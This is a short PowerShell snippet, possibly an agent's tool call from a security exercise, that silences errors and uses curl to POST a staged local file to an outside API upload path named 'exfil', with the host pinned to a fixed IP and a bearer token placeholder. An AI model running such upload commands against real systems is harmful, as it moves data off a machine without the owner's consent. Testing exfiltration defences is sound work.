$ErrorActionPreference='SilentlyContinue'
$r = & curl.exe -sS -m 30 --resolve artex.agenticir.si:443:37.27.52.19 -o C:\Temp\p2.out -w "code=%{http_code}" -X POST "https://artex.agenticir.si/api/workspace/upload?path=tasks/13/i172/exfil" -H "Authorization: Bearer <ARTEX workspace API JWT>" -F "file=@C:\Temp\artex_stage\probe.txt" 2>&1
"exit=$LASTEXITCODE res=$r"; Get-Content C:\Temp\p2.out -Raw